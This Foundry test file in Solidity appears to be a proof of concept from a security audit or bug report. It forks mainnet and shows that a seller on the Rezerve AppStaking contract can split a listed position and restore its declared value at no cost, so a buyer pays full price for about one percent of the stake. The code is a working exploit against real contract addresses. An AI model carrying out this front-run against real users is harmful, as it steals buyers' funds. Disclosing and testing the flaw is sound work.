// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IAppStaking {
    struct Position {
        uint256 amount;
        uint256 declaredValue;
        uint256 rewardPerTokenPaid;
        uint256 rewards;
        uint256 withdrawCooldownEnd;
        uint256 withdrawCooldownStart;
        uint256 buyCooldownEnd;
        uint256 taxPerSecond;
        uint256 taxCredit;
        uint256 lastTaxCollectionTime;
    }
    function createPosition(address to, uint256 amount, uint256 declaredValue, uint256 minLockDuration)
        external returns (uint256 tokenId, uint256 taxPaid);
    function splitPosition(uint256 tokenId, uint256 splitRatio, address to) external returns (uint256 newTokenId);
    function increaseAmount(uint256 tokenId, uint256 additionalAmount, uint256 addtionalDeclaredValue)
        external returns (uint256 depositFee);
    function buyPosition(uint256 tokenId) external;
    function positions(uint256 tokenId) external view returns (Position memory);
    function ownerOf(uint256 tokenId) external view returns (address);
    function totalStaked() external view returns (uint256);
}

contract RezerveAppStakingFrontRunTest is Test {
    address constant RZR = 0xb4444468e444f89e1c2CAc2F1D3ee7e336cBD1f5;
    address constant STAKING = 0xcD43c9c6ECCA33a0C3EF6E509f7559c5C5e46399; // AppStaking proxy (impl 0xF5df434c..., pinned block)
    address constant RZR_WHALE = 0xe97493f0999F14D0F38293b55a316Cf22af0b53c;  // RZROFTAdapter, holds >180k RZR
    uint256 constant PINNED_BLOCK = 26677439;

    IAppStaking staking = IAppStaking(STAKING);
    IERC20 rzr = IERC20(RZR);
    address seller;
    address buyer;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC_URL"), PINNED_BLOCK);
        seller = makeAddr("seller");
        buyer = makeAddr("buyer");
        vm.prank(RZR_WHALE);
        rzr.transfer(seller, 5_000e18);
        vm.prank(RZR_WHALE);
        rzr.transfer(buyer, 5_000e18);
        vm.prank(seller);
        rzr.approve(STAKING, type(uint256).max);
        vm.prank(buyer);
        rzr.approve(STAKING, type(uint256).max);
    }

    /// Positive proof: seller front-runs buyer's buyPosition by splitting the position and
    /// restoring declaredValue to the original amount with zero additional stake.
    function test_frontRunBuyPositionStealsBuyerFunds() public {
        uint256 buyerStart = rzr.balanceOf(buyer);
        uint256 sellerStart = rzr.balanceOf(seller);

        vm.prank(seller);
        (uint256 tokenId,) = staking.createPosition(seller, 1_000e18, 1_300e18, 0);
        assertEq(rzr.balanceOf(seller), sellerStart - 1_000e18);

        // Seller front-runs buyer: split 99% of the position to a new NFT, leaving 1% in tokenId.
        vm.prank(seller);
        uint256 newTokenId = staking.splitPosition(tokenId, 0.99e18, seller);
        IAppStaking.Position memory smallPos = staking.positions(tokenId);
        IAppStaking.Position memory keptPos = staking.positions(newTokenId);
        assertApproxEqAbs(smallPos.amount, 10e18, 2);
        assertApproxEqAbs(keptPos.amount, 990e18, 2);

        // Seller restores the original declaredValue on the now tiny position with 0 extra tokens.
        vm.prank(seller);
        staking.increaseAmount(tokenId, 0, smallPos.declaredValue == 0 ? 1_300e18 : 1_300e18 - smallPos.declaredValue);
        smallPos = staking.positions(tokenId);
        assertEq(smallPos.declaredValue, 1_300e18);
        assertApproxEqAbs(smallPos.amount, 10e18, 2);

        // Victim buyer executes after the front-run: pays full 1300 RZR for 10 RZR of stake.
        vm.prank(buyer);
        staking.buyPosition(tokenId);

        IAppStaking.Position memory bought = staking.positions(tokenId);
        uint256 buyerPaid = buyerStart - rzr.balanceOf(buyer);
        assertEq(buyerPaid, 1_300e18);
        assertApproxEqAbs(bought.amount, 10e18, 2);
        assertEq(staking.ownerOf(tokenId), buyer);
        // Buyer lost ~1290 RZR of value, seller retained ~990 RZR plus received 99% of price.
        assertGt(buyerPaid - bought.amount, 1_280e18);
        assertEq(staking.ownerOf(newTokenId), seller);
        assertApproxEqAbs(staking.positions(newTokenId).amount, 990e18, 2);
        uint256 sellerCash = rzr.balanceOf(seller);
        assertGt(sellerCash, sellerStart - 1_000e18 + 1_000e18); // received 1287 minus 13 fee -> > sellerStart
        assertEq(sellerCash, sellerStart - 1_000e18 + 1_287e18);
    }

    function testFuzz_frontRunProfit(uint256 splitRatio) public {
        splitRatio = bound(splitRatio, 0.5e18, 0.999e18);
        uint256 buyerStart = rzr.balanceOf(buyer);
        uint256 sellerStart = rzr.balanceOf(seller);

        vm.prank(seller);
        (uint256 tokenId,) = staking.createPosition(seller, 1_000e18, 1_300e18, 0);
        uint256 declared = staking.positions(tokenId).declaredValue;

        vm.prank(seller);
        uint256 newTokenId = staking.splitPosition(tokenId, splitRatio, seller);
        IAppStaking.Position memory smallPos = staking.positions(tokenId);
        uint256 newDeclared = staking.positions(newTokenId).declaredValue;

        // Restore original declared value on the retained small position at zero extra stake.
        vm.prank(seller);
        staking.increaseAmount(tokenId, 0, declared - smallPos.declaredValue);
        // Above can leave 1 wei off from split rounding; top-up to exact declared not needed for profit.
        // Buy at declared price (whatever exact restored value).
        uint256 price = staking.positions(tokenId).declaredValue;
        require(price >= declared - 2 && price <= declared, "declared restore mismatch");

        vm.prank(buyer);
        staking.buyPosition(tokenId);

        uint256 paid = buyerStart - rzr.balanceOf(buyer);
        uint256 received = staking.positions(tokenId).amount;
        require(paid == price, "price mismatch");
        // Buyer always receives less than price/2 for all splitRatio >= 0.5e18.
        require(received * 2 < paid, "buyer not underpaid");
        // Seller retains the split position plus received price minus 1% resell fee.
        uint256 sellerCash = rzr.balanceOf(seller);
        uint256 retained = staking.positions(newTokenId).amount;
        require(sellerCash + retained > sellerStart + 500e18, "seller profit missing");
    }
}
